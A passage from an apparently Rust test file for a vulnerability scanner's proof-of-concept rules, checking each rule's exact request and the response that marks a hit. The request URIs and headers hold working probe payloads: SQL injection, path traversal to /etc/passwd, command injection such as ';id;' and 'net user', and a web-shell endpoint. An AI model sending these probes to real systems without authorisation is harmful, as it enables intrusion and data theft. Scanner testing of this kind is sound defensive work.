    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0869_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(869).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(requests[0].uri, r####"/cgi-bin/get_file.php"####);
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            101, 11, 232, 161, 116, 84, 53, 143, 21, 210, 75, 14, 45, 86, 87, 248, 95, 65, 87, 49,
            161, 174, 58, 163, 2, 209, 166, 198, 114, 49, 183, 23
        ]
    );
    let good = Response {
        code: 200,
        body: r####"etc/passwd"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0874_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(874).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/index.php?s=api/goods_detail&goods_id=1%20and%20updatexml(1,concat(0x7e,md5(1),0x7e),1)"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 418,
        body: r####"c4ca4238a0b923820dcc509a6f75849"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let different_status = Response { code: 503, ..good };
    assert!(poc::evaluate(rule, Phase::Scan, &[different_status]).unwrap());
}

#[test]
fn callback_0875_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(875).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/index.php?s=apigoods/get_goods_detail&id=1%20and%20updatexml(1,concat(0x7e,md5(1),0x7e),1)"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 418,
        body: r####"c4ca4238a0b923820dcc509a6f75849"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let different_status = Response { code: 503, ..good };
    assert!(poc::evaluate(rule, Phase::Scan, &[different_status]).unwrap());
}

#[test]
fn callback_0879_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(879).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/public/index.php?s=/index/qrcode/download/url/L2V0Yy9wYXNzd2Q="####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root:"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0908_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(908).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(requests[0].uri, r####"/api/ping?count=5&host=;id;"####);
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"uid="####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0955_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(955).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/admin/cert_download.php?file=pqpqpqpq.txt&certfile=cert_download.php"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"readfile"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0977_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(977).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(requests[0].uri, r####"/services%20/WorkflowServiceXml"####);
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![
            (r####"Cmd"####.to_string(), r####"net user"####.to_string()),
            (
                r####"Content-type"####.to_string(),
                r####"text/xml"####.to_string()
            )
        ]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            190, 34, 123, 223, 243, 125, 109, 240, 61, 86, 208, 121, 145, 235, 231, 6, 173, 186,
            179, 200, 23, 79, 69, 218, 97, 217, 36, 160, 223, 35, 54, 113
        ]
    );
    let good = Response {
        code: 500,
        body: r####"VulTest"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_1021_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(1021).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(requests[0].uri, r####"/?location=search"####);
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            221, 108, 36, 36, 127, 5, 254, 189, 15, 94, 0, 164, 47, 253, 168, 237, 58, 182, 160,
            38, 229, 99, 188, 142, 100, 124, 113, 29, 143, 52, 91, 90
        ]
    );
    let good = Response {
        code: 500,
        body: r####"phpinfo()"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_1030_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(1030).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(
        requests[0].uri,
        r####"/download.php?&class=vpn&toolname=../../../../../../../../etc/passwd"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_1031_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(1031).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(requests[0].uri, r####"/web_shell_cmd.gch"####);
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            141, 24, 4, 229, 148, 140, 30, 89, 202, 227, 247, 44, 238, 246, 140, 171, 59, 24, 58,
            4, 149, 88, 83, 85, 135, 211, 241, 216, 70, 64, 34, 128
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_1062_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(1062).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(requests[0].uri, r####"/casmain.xgi"####);
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            235, 243, 202, 52, 55, 14, 196, 69, 32, 187, 13, 142, 58, 126, 216, 228, 35, 212, 198,
            47, 220, 9, 162, 229, 201, 185, 37, 76, 66, 152, 187, 18
        ]
    );
    let good = Response {
        code: 200,
        body: r####"for 16-bit app support"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}
